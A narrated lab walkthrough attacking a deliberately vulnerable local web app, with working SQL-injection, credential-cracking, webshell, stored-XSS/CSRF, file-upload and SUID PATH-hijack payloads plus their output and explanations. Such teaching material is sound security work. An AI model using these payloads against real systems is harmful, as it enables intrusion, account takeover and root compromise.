# ATTACK_FLOW.md — Narrated Walkthrough (screen-recording script)

**Target:** `http://localhost:8088` (intentionally vulnerable lab — isolated host only)
**Two windows on screen:** a **browser** (left) and a **terminal** (right).
All commands below were executed against the running stack and produced the
output shown in blockquotes. Every output is real.

> ⚠️ This application is deliberately insecure. Run it only inside the Docker
> lab on a machine you control. Never expose it to a network you do not own.

---

## 0. Bring the lab up (pre-recording)

```bash
docker compose up -d --build        # builds web image, starts web + db
# wait ~20s for MySQL to finish initialising
docker compose ps                   # both containers "Up"
```

Open `http://localhost:8088` in the browser. You should see the **VulnShop**
landing page with three modules and the two lab accounts:

| Username | Password        | Role  |
|----------|-----------------|-------|
| admin    | `S3cureAdmin!`  | admin |
| alice    | `password123`   | user  |

> The attacker is assumed **not** to know these. Attack 1 bypasses and extracts
> them from scratch.

---

# ATTACK 1 — SQL Injection → Webshell → Root

**Modules:** `/vuln-sqli/login.php` (auth bypass + injection point) and
`/vuln-sqli/search.php` (UNION extraction + `INTO OUTFILE` webshell).

### Step 1 — Authentication bypass (on screen: browser)

1. Browse to **SQLi → Legacy Login** (`/vuln-sqli/login.php`).
2. In **Username** type: `admin'-- -`  ·  In **Password** type anything, e.g. `x`.
3. Click **Sign in**.

**On screen:** the page prints `Login OK — welcome admin (role: admin)` and
echoes the query it ran.

Terminal equivalent:

```bash
curl -s "http://localhost:8088/vuln-sqli/login.php" \
  --data-urlencode "username=admin'-- -" \
  --data-urlencode "password=wrongpass" | grep -oE "Login OK[^<]*|SELECT[^<]*"
```

> ```
> Login OK — welcome admin (role: admin)
> SELECT id, username, role FROM users WHERE username='admin'-- -' AND password='807571bd186321775fb2fbcdc0af28c7'
> ```

**Why it works:** the username is concatenated straight into
`...WHERE username='$u' AND password='$p'`. Supplying `admin'-- -` closes the
string and comments out the entire password check (`-- ` is a MySQL comment;
the trailing `-` just gives the comment a body). The DB returns the admin row,
so the app logs us in without a password.

### Step 2 — Find the writable directory (on screen: browser address bar)

Browse to **SQLi → Search** (`/vuln-sqli/search.php`) and enter in the box:

```
zzz' UNION SELECT 1,@@secure_file_priv,3-- -
```

Terminal equivalent:

```bash
curl -s -G "http://localhost:8088/vuln-sqli/search.php" \
  --data-urlencode "q=zzz' UNION SELECT 1,@@secure_file_priv,3-- -" \
  | grep -oE "<td>[^<]*</td>" | sed 's/<[^>]*>//g'
```

> ```
> 1
> /var/www/html/vuln-sqli/dump/
> 3
> ```

**Why it works:** the search runs `SELECT id,name,price FROM products WHERE
name LIKE '%$q%'` — three columns. `zzz` matches no product, then our `UNION
SELECT` (also three columns) appends a row we control. `@@secure_file_priv`
reveals the one directory MySQL may write files to. (That directory is a
Docker volume shared into the web container's docroot — remember it.)

### Step 3 — Extract credentials (on screen: browser)

Search box:

```
zzz' UNION SELECT id,CONCAT(username,0x3a,password),role FROM users-- -
```

> ```
> 1   admin:095dc5fefafb9cf5dec57ac7073b4cf7   admin
> 2   alice:482c811da5d5b4bc6d497ffa98491e38   user
> ```

Crack the MD5 hashes offline (weak hashing — another finding):

```bash
echo '095dc5fefafb9cf5dec57ac7073b4cf7' > hashes.txt
echo '482c811da5d5b4bc6d497ffa98491e38' >> hashes.txt
hashcat -m 0 -a 0 hashes.txt rockyou.txt       # or: john --format=raw-md5
```

> `095dc5fefafb9cf5dec57ac7073b4cf7` → `S3cureAdmin!`
> `482c811da5d5b4bc6d497ffa98491e38` → `password123`

**Why it works:** `0x3a` is a hex `:` separator. The UNION dumps the whole
`users` table through the search results. Passwords are unsalted MD5, so they
fall instantly to a wordlist.

### Step 4 — Drop a webshell with `INTO OUTFILE` (on screen: browser)

Search box (one line):

```
zzz' UNION SELECT '<?php system($_GET[0]); ?>','','' INTO OUTFILE '/var/www/html/vuln-sqli/dump/shell.php'-- -
```

Terminal equivalent:

```bash
curl -s -G "http://localhost:8088/vuln-sqli/search.php" \
  --data-urlencode "q=zzz' UNION SELECT '<?php system(\$_GET[0]); ?>','','' INTO OUTFILE '/var/www/html/vuln-sqli/dump/shell.php'-- -" \
  -o /dev/null -w "HTTP %{http_code}\n"
```

> `HTTP 200`

Now **execute commands** by visiting the dropped file:

```bash
curl -s "http://localhost:8088/vuln-sqli/dump/shell.php?0=id"
```

> ```
> uid=33(www-data) gid=33(www-data) groups=33(www-data),999(sqlshare)
> ```

**Why it works:** the application user holds the global `FILE` privilege and
`secure_file_priv` points at a directory that is **mounted under Apache's
docroot**. So MySQL writes our PHP one-liner to disk and Apache then serves
*and executes* it. We now have remote command execution as the web user
`www-data`.

### Step 5 — Privilege escalation to root (on screen: terminal via webshell)

There is a SUID-root helper, `/usr/local/bin/backup-helper`, that calls `tar`
**by name** (no absolute path). We hijack `$PATH` so our own `tar` runs as root.

```bash
curl -s -G "http://localhost:8088/vuln-sqli/dump/shell.php" --data-urlencode \
'0=cd /tmp && printf "#!/bin/sh\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n" > tar && chmod +x tar && PATH=/tmp:$PATH /usr/local/bin/backup-helper && /tmp/rootbash -p -c "id; cat /root/flag.txt"'
```

> ```
> uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data),999(sqlshare)
> FLAG{root_access_achieved_in_lab}
> ```

**On screen:** `euid=0(root)` and the contents of `/root/flag.txt`, a file
mode `600` that `www-data` cannot even read — proof of full root compromise.

**Why it works:**
- `backup-helper` is `-rwsr-xr-x root root` (SUID). It does `setuid(0)` then
  `system("tar ...")`. After `setuid(0)` the real UID is also 0, so the shell
  spawned by `system()` keeps root and does not drop privileges.
- `system()` resolves `tar` through `$PATH`. We put `/tmp` first and placed a
  fake `tar` there, so **our script runs as root**. It copies `/bin/bash` to a
  SUID root `rootbash`. `rootbash -p` then gives a root-capable shell.

**Attack 1 chain:** SQLi auth bypass → UNION dump (creds + writable dir) →
`INTO OUTFILE` webshell → RCE as `www-data` → SUID PATH-hijack → **root**.

---

# ATTACK 2 — Stored XSS → CSRF

**Modules:** `/vuln-xss-csrf/comment.php` (stored XSS) and
`/vuln-xss-csrf/change_email.php` (state change with no CSRF token).

### Step 1 — Plant the stored payload (on screen: browser, as anyone)

On the **Comments** page post this comment:

```html
<script>fetch("/vuln-xss-csrf/change_email.php",{method:"POST",headers:{"Content-Type":"application/x-www-form-urlencoded"},credentials:"include",body:"email=attacker@evil.test"});</script>
```

Confirm it is stored **unencoded** (the browser will run it):

```bash
curl -s "http://localhost:8088/vuln-xss-csrf/comment.php" | grep -F '<script>fetch('
```

> ```
> <script>fetch("/vuln-xss-csrf/change_email.php",{method:"POST", ... body:"email=attacker@evil.test"});</script>
> ```

**Why it works:** `comment.php` echoes the body with `echo $row['body'];` — no
`htmlspecialchars()`, no Content-Security-Policy. Whatever HTML/JS you store
runs in every visitor's browser.

### Step 2 — Victim views the page; the forged request fires itself

**On screen:** in a fresh browser profile, log in as the victim **admin**
(`/login.php`, `admin` / `S3cureAdmin!`), then simply open the **Comments**
page. Nothing else. Watch the Network tab: a `POST change_email.php` appears on
its own, and the account email silently changes.

This was verified with a real headless browser (Playwright). The admin only
logged in and loaded the comments page:

> ```
> [*] Forged POST observed: POST .../vuln-xss-csrf/change_email.php -> 200
> [*] POST body sent by the injected script: email=browser-xss-csrf@evil.test
> [*] document.title after payload ran: XSS-FIRED
> ```

Database before vs. after the admin merely viewed the page:

> ```
> BEFORE:  admin   admin@lab.local
> AFTER:   admin   browser-xss-csrf@evil.test
> ```

Terminal-only proof that the endpoint itself has no CSRF defence (just the
session cookie, no token, no Referer check needed):

```bash
# admin establishes a session
curl -s -c admin.jar "http://localhost:8088/login.php" \
  --data-urlencode "username=admin" --data-urlencode "password=S3cureAdmin!" -o /dev/null
# forged POST carrying only that cookie
curl -s -b admin.jar "http://localhost:8088/vuln-xss-csrf/change_email.php" \
  --data-urlencode "email=pwned@attacker.evil" -o /dev/null
```

> ```
> BEFORE:  admin@lab.local
> AFTER:   pwned@attacker.evil
> ```

**Why it works:** `change_email.php` performs a state change on `POST` using
only the ambient session cookie. There is **no anti-CSRF token**, no origin/
Referer check, and the session cookie sets no restrictive `SameSite`. The
stored XSS runs in the admin's own authenticated session, so its `fetch()`
carries the admin's cookie and the server honours it. XSS defeats any
token-based CSRF defence anyway, because script in the page can read the token
— which is why both bugs must be fixed.

**Attack 2 chain:** attacker stores one comment → admin views the page →
attacker-controlled JS runs as admin → account email hijacked (the first step
of an account takeover: redirect password resets to the attacker).

---

# ATTACK 3 — Unrestricted Upload → RCE → Root

**Module:** `/vuln-upload/upload.php` → saves into
`/vuln-upload/uploads/` where PHP executes.

### Step 1 — Upload a PHP webshell (on screen: browser)

Create `evil.php`:

```php
<?php system($_GET["cmd"]); ?>
```

On the **Upload** page choose `evil.php` and click **Upload**. The page prints
a link to it.

Terminal equivalent:

```bash
printf '%s\n' '<?php system($_GET["cmd"]); ?>' > evil.php
curl -s "http://localhost:8088/vuln-upload/upload.php" -F "file=@evil.php" \
  | grep -oE "Uploaded: [^<]*"
```

> `Uploaded: evil.php`

### Step 2 — Execute commands (on screen: browser address bar)

```bash
curl -s "http://localhost:8088/vuln-upload/uploads/evil.php?cmd=id"
```

> ```
> uid=33(www-data) gid=33(www-data) groups=33(www-data),999(sqlshare)
> ```

**Why it works:** `upload.php` takes only `basename($_FILES['file']['name'])`
and moves the file straight into `uploads/`. No extension allow-list, no MIME
check, no content inspection, no re-encode. The directory is under the docroot
with PHP execution enabled, so requesting the file runs it.

### Step 3 — Escalate to root (same vector as Attack 1)

```bash
curl -s -G "http://localhost:8088/vuln-upload/uploads/evil.php" --data-urlencode \
'cmd=cd /tmp && printf "#!/bin/sh\ncp /bin/bash /tmp/rootbash\nchmod 4755 /tmp/rootbash\n" > tar && chmod +x tar && PATH=/tmp:$PATH /usr/local/bin/backup-helper && /tmp/rootbash -p -c "id; echo PWNED-BY-UPLOAD > /root/pwned_by_upload.txt; cat /root/pwned_by_upload.txt; cat /root/flag.txt"'
```

> ```
> uid=33(www-data) gid=33(www-data) euid=0(root) groups=33(www-data),999(sqlshare)
> PWNED-BY-UPLOAD
> FLAG{root_access_achieved_in_lab}
> ```

**On screen:** the upload webshell (which, a moment earlier, could not even
list `/root`) writes a new file *into* `/root` and reads the root-only flag —
full compromise from a single uploaded file.

**Attack 3 chain:** unauthenticated file upload → webshell → RCE as `www-data`
→ SUID PATH-hijack → **root**.

---

## Reset between takes / tear down

```bash
# fresh DB + clean volumes (re-seeds users/comments, clears dropped shells):
docker compose down -v && docker compose up -d --build
# full removal:
docker compose down -v --rmi local
```

## One-line summary for the narrator

> "Three independent roads to total compromise: a SQL-injection login that
> lets me dump the database and write a webshell; a comment box that runs my
> JavaScript in the admin's browser and hijacks their account; and an upload
> form that accepts a PHP shell. Each one lands me as the web user, and one
> careless SUID binary turns every one of them into root."
